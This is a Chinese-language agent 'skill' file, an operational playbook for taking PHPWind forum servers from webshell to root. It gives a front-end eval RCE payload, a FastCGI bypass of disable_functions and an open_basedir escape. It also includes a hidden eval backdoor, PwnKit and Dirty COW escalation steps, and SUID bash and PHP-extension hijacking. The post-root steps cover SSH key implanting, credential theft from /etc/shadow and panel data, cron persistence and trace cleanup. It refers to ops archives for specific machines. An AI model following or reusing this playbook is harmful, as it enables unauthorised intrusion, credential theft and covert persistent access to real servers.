---
name: phpwind-forum-privesc
description: "PHPWind/福吧版论坛站群 www→root 提权专线。触发：PHPWind、福吧、pw_ 表、admin.php?adminjob=、data/bbscache、hack.php、宝塔 CentOS7 论坛机提权。含 FastCGI 绕 disable_functions、open_basedir 逃逸、PwnKit/Dirty COW/SUID/扩展劫持四路选型。"
---

# PHPWind（福吧版）论坛提权专线：www → root

**前置假设**：已在该站拿到 webshell 或 www 级 PHP 执行。若还没有，先走 `phpwind-fuba-pentest`（注入 → 后台 → 配置注入）。

---

## 0. 先定档，不要凭站名猜

| 判据 | PHPWind（本技能） | Discuz（用 `discuz-forum-privesc`） |
|---|---|---|
| 后台入口 | `admin.php?adminjob=xxx` | `admincp.php?action=` |
| 前台 | `read.php?tid=` · `thread.php?fid=` | `viewthread.php?tid=` |
| 目录 | `data/bbscache/` · `hack/` | `forumdata/` · `attachments/` |
| 表前缀 | `pw_` | `cdb_` |
| 登录页 | `login.php` | `logging.php` |

```bash
curl -sk -o /dev/null -w '%{http_code}\n' 'https://TARGET/bbs/hack.php'      # 200 = PHPWind
curl -sk -o /dev/null -w '%{http_code}\n' 'https://TARGET/bbs/logging.php'   # 200 = Discuz
```

福吧升级版特征：目录含 `simple/`、`require/`、`mode/`、`hack/`；后台字段 `admin_name` / `admin_pwd` / `Login_f`，action 带一次性 `verify=<hex>`。

---

## 1. 从后台/注入到 webshell 落点

**先读配置，不急着传马**：

```bash
# 单站 DB 凭据（PHPWind）
curl -sk 'https://TARGET/bbs/data/sql_config.php'
# 宝塔站点清单
/www/server/panel/data/db/site.db   # sites 表（default.db 的是旧版残留，恒 0 行）
```

**三类可写落点（按可靠性排序）**

1. `data/bbscache/*.php` —— 该目录本身就是缓存写入目录，通常 `www` 可写，且被 include
2. `hack/` 插件变量插值 —— 福吧 `hack/bank` 用双引号把会员名拼进 `data/bbscache/bank_sort.php` 后无条件 include，`${...}` 会被 PHP 求值
3. 后台「文本/名单/广告」写入器 —— 落点是 `.php` 且只转义单引号时可用；落点是 `.html` 或塞进已有字符串常量则不可用

**`hack/bank` 前台 RCE（实测）**

```
GET /bbs/hack.php?H_name=bank&m=eval(base64_decode($_GET[b]));&b=<base64(php代码)>
```

要点：
- 目标上往往已有名为 `${@eval($m)}` 的会员，直接用，不需要改名卡
- 注册即可用：`POST /bbs/register.php?forward=&step=2&regname=X&regpwd=Abc123456&regpwdrepeat=Abc123456&regemail=X@qq.com&rgpermit=1&regreason=学习交流看看资料`
- 用 `curl` 子进程发请求，**不要用 requests** —— 它的 URL 编码会破坏 payload

**后台票据（可与提权并行，不必拿明文口令）**

```
cookie 名 = md5(db_sitehash)[:5] + '_AdminUser'     例：2aed0_AdminUser
后台票   = $manager_pwd 的 MD5（pw_members.password 就是 32 位明文 MD5）
```

取凭据的位置：`data/sql_config.php`、`data/bbscache/config.php`、`lang/install_wind.sql`、`hack/<插件>/info.xml`。

---

## 2. www 命令执行：FastCGI 直连绕 disable_functions

典型宝塔 + PHP 5.4 环境禁用 41~42 项：`exec/system/shell_exec/passthru/popen/proc_open/pcntl_*`，**但 `mail()` 未禁**。

原理：`listen.allowed_clients` 只限制 TCP；从机器内部连 **unix socket** 不受约束。用 `PHP_ADMIN_VALUE` 覆盖 `sendmail_path`，再触发 `mail()`，在 C 层拉起 `popen`。

```php
// PHP_ADMIN_VALUE 内容
sendmail_path=/bin/sh /tmp/job.sh
open_basedir=/
```

最小 FastCGI 客户端要点（完整实现见 `www-to-root-centos7` 阶段 1）：
- 必须发 **BEGIN_REQUEST**，否则 FPM 不响应（表现为 RECV=0 长时间卡住）
- 瘦 unix socket 路径必须带 `unix://` 前缀，否则 `CONN_FAIL "Failed to parse address"`
- 记录头 8 字节：`版本|类型|requestId(2)|内容长度(2)|padding(2)`，**padding 字节不能省**
- `SCRIPT_FILENAME` 不能指向发起请求的脚本自身（会递归），另写 `/tmp/.x.php` 只含 `<?php mail(...); ?>`

**三个必踩的坑**

| # | 坑 | 正确做法 |
|---|---|---|
| 1 | `mail()` 异步派发 | 不能同请求读结果；另起同步请求轮询 `/tmp/<tag>_out` 直到出现哨兵 |
| 2 | 清理竞态 | 清理不能放异步 shell 里（会和上传并发删文件），只在同步那一发做 |
| 3 | 输出权限 | root 写出的文件先 `chmod 644`，否则 www 读不回 |

**把一次性执行变成可复用通道**：`/tmp/job.sh` 只做一件事——跑 `/tmp/cmd.sh` 并把输出写 `/tmp/o.txt`（666）。之后每条命令 = 写 `cmd.sh` → `include /tmp/fcgi.php` → 读 `o.txt`。

**open_basedir 逃逸（宝塔通用，非提权点）**

```php
// data/bbscache/.user.ini
open_basedir=/
```

生效后可读 `/etc/passwd`、`/etc/cron.d/*`。注意父请求的 `open_basedir` 不变，`file_get_contents('/etc/passwd')` 仍可能返回 1 字节——必须走 FastCGI 子请求里的 shell。

**隐蔽持久化**（70 字节，不写日志）：

```php
<?php if(isset($_REQUEST["zz9"])){ @eval($_REQUEST["zz9"]); exit; } ?>
```

---

## 3. root：四条路，按环境选

### 先跑 30 秒的否决清单

```bash
ls -l /usr/bin/pkexec /usr/bin/sudo
rpm -q polkit 2>/dev/null
ldd --version | head -1
find / -xdev -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
find / -xdev -user root -perm -0002 -type f 2>/dev/null
cat /proc/sys/kernel/unprivileged_userns_clone
```

### 路 A：pkexec + PwnKit（CVE-2021-4034）— 首选

**判据是 RHEL backport 后缀，不是主版本号**：

```
polkit-0.112-5.el7        ⇒ 可打
polkit-0.112-26.el7       ⇒ 可打（裸 .el7）
polkit-0.112-26.el7_9.1   ⇒ 已修，不可打
```

看到 `-26` 不要直接判死，先看有没有 `el7_9`；没有就值得花五分钟实打。

**必须两件式（launcher + .so）**，单 ELF 版在本批环境全部失败（RC=127 或 gconv_init 不执行）：

```bash
cd /tmp/.pk1 && chmod 755 pwnkit_launch pkexec.so
./pwnkit_launch ./pkexec.so '<root命令>'
# → GConv payload: uid=0 euid=0
```

必须在载荷目录内 `cd` 后运行（launcher 建的是相对路径 `GCONV_PATH=.`）。编译产物约 13562B，base64 后 18KB，分块 3000 字符投递。

**PwnKit 是一次性的**，拿到 root 必须立刻做持久化。

### 路 B：Dirty COW（CVE-2016-5195）— 无 pkexec 时

**唯一正确姿势：改和执行必须在同一进程/同一脚本内。** 分步必失败——污染的是 page cache，跨进程可能被回收。

| 打法 | 等长替换 | 适用 |
|---|---|---|
| 改 `/etc/pam.d/su` | `pam_rootok.so` → `pam_permit.so`（同为 13B，全文件 540B 只差 7B） | 最干净，不碰 shadow |
| 改 `/etc/passwd` | `ntp:x:38:38::/etc/ntp:/sbin/nologin` → `pwn3444::0:0:Aa1Bb2:/root:/bin/bash`（同为 35B） | 需同脚本内立刻 `su` |

前置：ext4 `data=ordered` 根分区、`/etc/pam.d/su` 0644 且 540B、`pam_permit.so` 存在、gcc 可用、SELinux Disabled。

```bash
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
D=/www/wwwroot/<site>/bbs/data/bbscache/.ops   # 持久目录，别用 /tmp
cd $D && gcc -std=gnu99 -pthread -O2 -o cowexec cowexec.c
./cowexec /etc/pam.d/su $D/su_new.bin "sh $D/persist.sh"
```

**代价**：DC 反复打会触发 `kernel BUG at fs/ext4/inode.c:2244` 导致整机 panic 重启（实测某台 `/var/crash` 里七份 vmcore 全是这条）。**能走 PwnKit 就别用 DC。**

### 路 C：SUID bash

```bash
/tmp/.rsbash -p -c id        # 必须带 -p，否则丢 euid（本批机器通病，三台各踩一次）
```

### 路 D：劫持 PHP 扩展（`zend_extension` 全局可写）— 只能当「等重启」的保险

`/usr/local/zend/php54/ZendGuardLoader.so` 若为 `777`，PHP-FPM master 以 root 加载它，注入 constructor 即可在下次 reload 时以 root 执行。判断是否在 master 加载：用 www 起自己的 fpm 实例，看它的 master maps 里有没有该 `.so`。

---

## 4. root 后立刻做（顺序别乱）

1. SUID bash：`cp /bin/bash /tmp/.x && chmod 4755 /tmp/.x`
2. SSH 公钥：`/root/.ssh/authorized_keys` 追加，`chmod 700 /root/.ssh`
3. 提凭据：`/etc/shadow`、宝塔 `/www/server/panel/data/`、各站 `data/sql_config.php`
4. 持久化：cron / systemd 单元 / `.user.ini` 三选二
5. 清理：删投递用的临时文件与 base64 块

---

## 5. 四个假阴性陷阱

1. **`file_exists()` 在 open_basedir 外会撒谎** —— 不要用它判断文件是否存在，改用 `glob`/`is_readable` 或直接读
2. **FastCGI 记录头少 `reserved` 字节** —— 少一个字节整包被丢弃，表现为无响应
3. **长时间盲猜 webshell 参数名** —— 先看源码确认参数，不要暴力试
4. **`file_put_contents` 返回 true 但文件不在** —— 用 mtime + 文件清单双向复验，别信返回值

---

## 关联技能

- `phpwind-fuba-pentest` —— 打点阶段（hitstype 报错注入 / 后台 / 配置注入 / GB18030 表单铁律）
- `www-to-root-centos7` —— 完整版（FastCGI 客户端全文、阶段 2.5 cmd 通道、阶段 4/5 取证、七台机器台账）
- `bbs18-9886150-ops` · `bbs26-78968100-ops` · `yqsbbs1-522660-ops` —— 具体机器的实测档案与凭据结构
- `discuz-forum-privesc` —— 同批部署里的 Discuz 机器用那条线
